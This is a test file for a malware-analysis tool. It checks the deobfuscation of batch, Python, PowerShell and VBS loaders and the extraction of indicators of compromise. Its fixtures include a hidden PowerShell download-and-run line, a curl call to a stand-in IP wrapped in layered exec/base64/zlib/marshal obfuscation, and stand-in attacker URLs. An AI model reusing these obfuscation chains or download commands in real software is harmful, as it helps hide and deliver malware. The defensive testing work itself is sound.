    from docutracex.parsers.bat_deobf import deobfuscate
    assert want in deobfuscate(src)["code"]


def test_batch_builtin_vars_only_with_modifiers() -> None:
    from docutracex.parsers.bat_deobf import deobfuscate
    assert deobfuscate("copy a.exe %PUBLIC%\\a.exe")["changed"] is False
    # A variable the script sets itself wins over the built-in value.
    assert "XY" in deobfuscate("set public=XYZ\necho %public:~0,2%")["code"]


def test_dosfuscation_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_dosfuscation.bat", _ms().dosfuscation_bat())
    bat = json.loads((res / "batch.json").read_text())
    sc = bat["scripts"][0]
    assert {"for-loop decode", "builtin-var slicing"} <= set(sc["deob_methods"])
    assert "call powershell -w hidden -c iwr http://invoice-files.example/Factura_2024-0613.ps1" in sc["code"]
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://invoice-files.example/Factura_2024-0613.ps1" in iocs


_PY_CORE = "import os\nos.system('curl http://198.51.100.9/x')\n"


def test_python_exec_chains() -> None:
    import base64
    import lzma
    import marshal
    import zlib
    from docutracex.parsers.py_layers import unwrap
    s = _PY_CORE
    for _ in range(6):
        s = f"import zlib, base64\nexec(zlib.decompress(base64.b64decode({base64.b64encode(zlib.compress(s.encode()))!r})))"
    r = unwrap(s)
    assert r["layers"] == 6 and r["code"] == _PY_CORE
    lam = ("_ = lambda __ : __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));"
           f"exec((_)({base64.b64encode(zlib.compress(_PY_CORE.encode()))[::-1]!r}))")
    assert unwrap(lam)["code"] == _PY_CORE
    alias = ("from base64 import b64decode as q\nd = '" + base64.b64encode(_PY_CORE.encode()).decode()
             + "'\neval(compile(q(d).decode(), '<s>', 'exec'))")
    assert unwrap(alias)["code"] == _PY_CORE
    co = compile(_PY_CORE, "<x>", "exec")
    ms = ("import marshal,lzma,base64\nexec(marshal.loads(lzma.decompress(base64.b85decode("
          f"{base64.b85encode(lzma.compress(marshal.dumps(co))).decode()!r}))))")
    r = unwrap(ms)
    assert r["kind"] == "marshal" and "os.system" in r["code"] and "http://198.51.100.9/x" in r["code"]
    # Nothing outside the decoding whitelist is evaluated.
    assert unwrap("exec(open('x').read())")["layers"] == 0
    assert unwrap("exec(__import__('os').popen('id').read())")["layers"] == 0


def test_python_pyarmor_detected(tmp_path: Path) -> None:
    from docutracex.parsers import python as P
    f = tmp_path / "armored.py"
    f.write_text("from pytransform import pyarmor_runtime\npyarmor_runtime()\n"
                 "__pyarmor__(__name__, __file__, b'PYARMOR\\x00\\x00')\n")
    res = P.analyze(f, tmp_path / "extracted", {})
    assert "py_pyarmor" in {x["rule"] for x in res["findings"]}


def test_exec_chain_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_exec_chain.py", _ms().exec_chain_py())
    py = json.loads((res / "python.json").read_text())
    rules = {f["rule"] for f in py["findings"]}
    assert {"py_exec_layers", "py_subprocess"} <= rules
    assert "urllib.request.urlretrieve(u, p)" in py["scripts"][0]["code"]
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://invoice-sync.example/Factura_2024-0613.exe" in iocs
    assert any("203.0.113.50" in v for v in iocs)


def _flat(nodes: list[dict]) -> list[dict]:
    out = []
    for n in nodes:
        out.append(n)
        out.extend(_flat(n.get("children") or []))
    return out


def test_inline_decoded_stages_are_nested_with_recipe(client) -> None:
    import json
    _, res = _analyze(client, "sample_xor_stager.ps1", _ms().xor_stager_ps1())
    tree = _tree(res)
    top = next(n for n in tree if n.get("recipe") == ["base64", "xor('inv')"])
    assert top["filename"].endswith(".ps1")
    child = next(n for n in top.get("children") or [] if n.get("recipe") == ["base64", "deflate"])
    assert "ps_download" in {f["rule"] for f in child.get("findings") or []}
    iocs = json.loads((res / "iocs.json").read_text())["iocs"]
    cmds = {i["value"] for i in iocs if i["type"] == "command"}
    assert not any("deobfuscated before" in c or "IO.MemoryStream" in c for c in cmds)
    assert "New-Object Net.WebClient" in cmds


def test_vbs_and_python_stages_are_nested(client) -> None:
    _, res = _analyze(client, "sample_xor_loader.vbs", _ms().xor_loader_vbs())
    vbs = [n for n in _flat(_tree(res)) if n.get("recipe") == ["hex", "xor('Factura0613')"]]
    assert vbs and vbs[0]["filename"].endswith(".vbs")
    _, res = _analyze(client, "sample_exec_chain.py", _ms().exec_chain_py())
    py = [n for n in _flat(_tree(res)) if (n.get("recipe") or [])[:2] == ["base85", "lzma"]]
    assert py and py[0]["filename"].endswith(".py")


def test_ioc_sources_skip_app_text_and_enrichment() -> None:
    from docutracex import ioc
    mods = {
        "netcheck": {"checks": [{"data": {"rdap": {"abuse_email": "anti-spam@isp-rdap.example"}}}]},
        "unlock": {"original_sha256": "a" * 64, "decrypted_sha256": "b" * 64},
        "archive": {"entries": [{"name": "visor.py", "stored_path": "extracted/notas.one"}]},
        "rtf": {"tools": {"rtfdump": {"command": "python rtfdump.py x", "error": "see rtfdump.py",
                                      "output": "http://evil.example/a"}},
                "findings": [{"detail": "[file:visor.py] found", "location": "file:notas.one",
                              "evidence": "http://cdn.example/x"}]},
        "java": {"scripts": [{"code": "import java.io.File; java.io.File f;"}]},
    }
    vals = {i["value"] for i in ioc.extract(ioc.sources_from_modules(mods))["iocs"]}
    assert {"http://evil.example/a", "http://cdn.example/x"} <= vals
    for noise in ("anti-spam@isp-rdap.example", "a" * 64, "b" * 64, "visor.py", "notas.one", "rtfdump.py", "java.io"):
        assert noise not in vals
